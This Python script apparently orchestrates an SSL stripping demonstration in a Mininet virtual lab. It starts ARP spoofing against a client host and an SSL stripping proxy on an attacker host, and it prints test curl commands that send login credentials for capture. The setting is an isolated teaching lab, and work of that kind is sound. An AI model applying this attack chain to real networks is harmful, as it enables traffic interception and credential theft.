#!/usr/bin/env python3
"""
Automated SSL Stripping Attack Demo
Runs the complete attack automatically in Mininet
"""

import sys
import time
import os

# Add src to path
sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'src'))

from mininet.net import Mininet
from mininet.node import OVSController
from mininet.cli import CLI
from mininet.log import setLogLevel, info
from mininet.link import TCLink
from src.topology import SSLStripTopology, configure_attacker, display_network_info

def run_attack_demo():
    """Run complete attack demo automatically"""

    setLogLevel('info')

    info('\n*** Creating network topology\n')
    topo = SSLStripTopology()
    net = Mininet(
        topo=topo,
        link=TCLink,
        controller=OVSController,
        autoSetMacs=True,
        autoStaticArp=False  # MUST be False for ARP spoofing to work!
    )

    info('*** Starting network\n')
    net.start()

    # Configure attacker
    configure_attacker(net)

    # Get hosts
    server = net.get('server')
    client = net.get('client')
    attacker = net.get('attacker')

    # Get project directory
    project_dir = os.path.dirname(os.path.abspath(__file__))

    # Start HTTPS server on server host
    info('\n*** Starting HTTPS server on server host\n')
    server.cmd(f'cd {project_dir} && python3 src/https_server.py --host 0.0.0.0 > /tmp/server.log 2>&1 &')
    time.sleep(3)

    # Verify server started
    result = server.cmd('netstat -tuln | grep :443')
    if '443' in result:
        info('*** HTTPS server started successfully on port 443\n')
    else:
        info('*** WARNING: HTTPS server may not have started!\n')
        info('*** Check /tmp/server.log for errors\n')
        info('*** Trying HTTP server on port 80 as fallback...\n')
        server.cmd(f'cd {project_dir} && python3 src/https_server.py --http-only --host 0.0.0.0 > /tmp/server_http.log 2>&1 &')
        time.sleep(2)

    # Display network info
    display_network_info(net)

    # Test connectivity
    info('*** Testing connectivity\n')
    result = net.pingAll()
    if result == 0:
        info('*** Connectivity test: SUCCESS (0% packet loss)\n')
    else:
        info(f'*** Connectivity test: {result}% packet loss\n')

    info('\n' + '='*70 + '\n')
    info('*** STARTING ATTACK\n')
    info('='*70 + '\n\n')

    # Start ARP spoofing on attacker
    info('*** Starting ARP spoofing on attacker host\n')
    attacker.cmd(f'cd {project_dir} && python3 src/arp_spoof.py --target 10.0.0.2 --gateway 10.0.0.1 > /tmp/arp_spoof.log 2>&1 &')
    time.sleep(3)
    info('*** ARP spoofing started (check /tmp/arp_spoof.log)\n')

    # Start SSL stripping on attacker
    info('*** Starting SSL stripping on attacker host\n')
    attacker.cmd(f'cd {project_dir} && python3 src/ssl_strip_wrapper.py > /tmp/ssl_strip.log 2>&1 &')
    time.sleep(3)
    info('*** SSL stripping started (check /tmp/ssl_strip.log)\n')

    info('\n' + '='*70 + '\n')
    info('*** ATTACK IS NOW ACTIVE!\n')
    info('='*70 + '\n\n')

    info('*** Attack Status:\n')
    info('  [+] ARP Spoofing: ACTIVE\n')
    info('  [+] SSL Stripping: ACTIVE\n')
    info('  [+] HTTPS Server: RUNNING\n\n')

    info('*** You can now test the attack:\n\n')
    info('  From Mininet CLI, try:\n')
    info('    mininet> client curl http://10.0.0.1/\n')
    info('    mininet> client curl -X POST http://10.0.0.1/login -d "username=admin&password=test123"\n\n')

    info('  Check server status:\n')
    info('    mininet> server netstat -tuln | grep -E ":80 |:443 "\n\n')

    info('  Check ARP cache (verify attack):\n')
    info('    mininet> client ip neigh show\n\n')

    info('*** Check captured credentials in:\n')
    info('    tail -f /tmp/ssl_strip.log\n')
    info('    tail -f results/logs/attack.log\n\n')

    info('*** Quick test commands saved in /tmp/test_commands.txt\n\n')

    # Save test commands to a file for easy reference
    with open('/tmp/test_commands.txt', 'w') as f:
        f.write('# SSL Stripping Attack - Test Commands\n\n')
        f.write('# Test basic connection:\n')
        f.write('client curl http://10.0.0.1/\n\n')
        f.write('# Test login (capture credentials):\n')
        f.write('client curl -X POST http://10.0.0.1/login -d "username=admin&password=test123"\n\n')
        f.write('# Verify ARP poisoning:\n')
        f.write('client ip neigh show\n\n')
        f.write('# Check server status:\n')
        f.write('server netstat -tuln | grep -E ":80 |:443 "\n\n')

    info('*** Entering Mininet CLI (type "exit" to stop)\n')
    info('*** All attack processes will be cleaned up on exit\n\n')

    try:
        CLI(net)
    except KeyboardInterrupt:
        info('\n*** Interrupted by user\n')
    finally:
        info('\n*** Stopping attack and cleaning up\n')

        # Stop all background processes
        attacker.cmd('pkill -f arp_spoof.py')
        attacker.cmd('pkill -f ssl_strip_wrapper.py')
        server.cmd('pkill -f https_server.py')

        # Cleanup iptables
        attacker.cmd('iptables -t nat -F')

        info('*** Stopping network\n')
        net.stop()

        info('\n*** Cleanup complete!\n')
        info('*** Check logs in /tmp/ and results/logs/\n\n')


if __name__ == '__main__':
    # Check for root
    if os.geteuid() != 0:
        print("[-] This script must be run as root (use sudo)")
        sys.exit(1)

    try:
        run_attack_demo()
    except Exception as e:
        print(f"\n[-] Error: {e}")
        import traceback
        traceback.print_exc()
        sys.exit(1)
